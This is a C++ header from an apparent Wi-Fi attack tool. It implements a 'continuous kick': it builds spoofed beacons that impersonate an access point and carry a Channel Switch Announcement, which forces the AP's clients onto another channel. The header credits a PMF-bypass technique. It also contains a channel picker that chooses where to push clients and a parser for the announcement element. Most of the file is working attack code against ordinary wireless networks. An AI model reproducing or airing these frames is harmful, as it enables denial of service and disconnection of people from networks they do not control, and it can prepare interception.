/* KickFrames — the frame half of the continuous kick: a spoofed Channel
 * Switch Announcement beacon (the AngryOxide PMF-bypass technique) and the
 * adjacent-channel picker that picks where it sends clients.
 *
 * Pure, like the devourer sta core it builds on: no JNI, no libusb, no
 * whyfiusb.cpp globals — the native kick loop calls these from its thread, and
 * the host-only KickFramesSelftest.cpp compiles the same bytes with plain g++.
 * Byte order: 802.11 is little-endian on the wire; every 16-bit field goes
 * through devourer::sta::put_le16, never a struct cast.
 */
#ifndef WHYFI_KICKFRAMES_H
#define WHYFI_KICKFRAMES_H

#include <cstdint>
#include <string>
#include <vector>

#include "sta/Dot11.h"

namespace whyfi {

/* ---- element IDs and values the kick adds to devourer's set -------------- */

enum : uint8_t {
  kEidCsa = 37,     /* Channel Switch Announcement, 802.11-2016 9.4.2.18 */
  kCsaModeNoTx = 1, /* Switch Mode 1: no further transmissions until the
                     * switch — the client stops hearing the real AP at once */
};

/* ---- beacon builder ----------------------------------------------------- */

/* A beacon for `bssid` that tells the BSS's clients to move to `newCh`.
 *
 * Impersonates the AP down to the fields a client checks before obeying a CSA:
 * broadcast DA, SA/BSSID both the AP, ESS capability, the AP's SSID, and a
 * DS Parameter Set still naming `currentCh` (a client that compares the
 * beacon's channel with its own will not follow a switch away from the
 * channel the AP was last heard on). The 8-byte timestamp stays zero — the
 * kick airs these back-to-back, not on a TBTT grid, and a client only needs
 * the IEs to switch. `count` is the CSA switch count, aired 5→1 by the
 * caller's beacon train.
 *
 * Returns an empty vector when `ssid` is past the 32-octet 802.11 limit
 * (append_ssid's refusal — a caller bug, not a condition to air anyway).
 * Sequence numbers are the caller's: assign_seq per beacon, since a train of
 * beacons all at sequence 0 is exactly what a duplicate detector eats.
 */
inline std::vector<uint8_t> buildCsaBeacon(const uint8_t bssid[6],
                                          const std::string& ssid, int currentCh,
                                          int newCh, int count) {
  static const uint8_t bcast[6] = {0xff, 0xff, 0xff, 0xff, 0xff, 0xff};
  std::vector<uint8_t> m =
      devourer::sta::mgmt_hdr(devourer::sta::kFcBeacon, bcast, bssid, bssid);
  m.resize(m.size() + 8, 0);         /* timestamp */
  devourer::sta::put_le16(m, 100);   /* beacon interval, 100 TU */
  devourer::sta::put_le16(m, 0x0001); /* capability: ESS */
  if (!devourer::sta::append_ssid(m, ssid)) return {};
  const uint8_t ds = (uint8_t)currentCh;
  devourer::sta::append_ie(m, devourer::sta::kEidDsParams, &ds, 1);
  const uint8_t csa[] = {kCsaModeNoTx, (uint8_t)newCh, (uint8_t)count};
  devourer::sta::append_ie(m, kEidCsa, csa, sizeof csa);
  return m;
}

/* ---- adjacent-channel picker -------------------------------------------- */

/* The channel a CSA should move clients to, given the channel the AP is on.
 *
 * 2.4 GHz (1–14): one channel up while that stays within 1..11 — the +1
 * clamp, so channel 10 tops out at 11 — otherwise one channel down, so 11..14
 * announce 10..13 and never the channel they are on. 5 GHz: the next 20 MHz
 * channel, ±4, kept inside the same band group ({36..64}, {100..144},
 * {149..165}) so the client lands on a channel its radio regards as valid;
 * the group edges step down because +4 would leave the group. Anything that
 * is not a channel we model — 0, 15..31, out of every group — returns 0 and
 * the caller refuses CSA rather than guessing (the kick thread never airs a
 * beacon built from a 0).
 */
inline int csaAdjacentChannel(int ch) {
  if (ch >= 1 && ch <= 14) return (ch < 11) ? ch + 1 : ch - 1;
  if (ch >= 36 && ch <= 64) return (ch + 4 <= 64) ? ch + 4 : ch - 4;
  if (ch >= 100 && ch <= 144) return (ch + 4 <= 144) ? ch + 4 : ch - 4;
  if (ch >= 149 && ch <= 165) return (ch + 4 <= 165) ? ch + 4 : ch - 4;
  return 0;
}

/* ---- CSA IE parser ------------------------------------------------------- */

/* Walk element-id/length pairs and fill `mode`/`newCh`/`count` from the
 * first Channel Switch Announcement (element 37).
 *
 * False — with no outputs touched beyond the caller's initial values — when
 * the element is absent, when its body is under 3 bytes, or when any
 * element's length overruns `len` (the truncated-element policy of
 * devourer's find_ie: stop, do not read past the buffer).
 */
inline bool parseCsaIe(const uint8_t* ies, size_t len, int& mode, int& newCh,
                      int& count) {
  size_t i = 0;
  while (i + 2 <= len) {
    const uint8_t eid = ies[i];
    const size_t elen = ies[i + 1];
    if (i + 2 + elen > len) return false;
    if (eid == kEidCsa) {
      if (elen < 3) return false;
      mode = ies[i + 2];
      newCh = ies[i + 3];
      count = ies[i + 4];
      return true;
    }
    i += 2 + elen;
  }
  return false;
}

} /* namespace whyfi */

#endif /* WHYFI_KICKFRAMES_H */
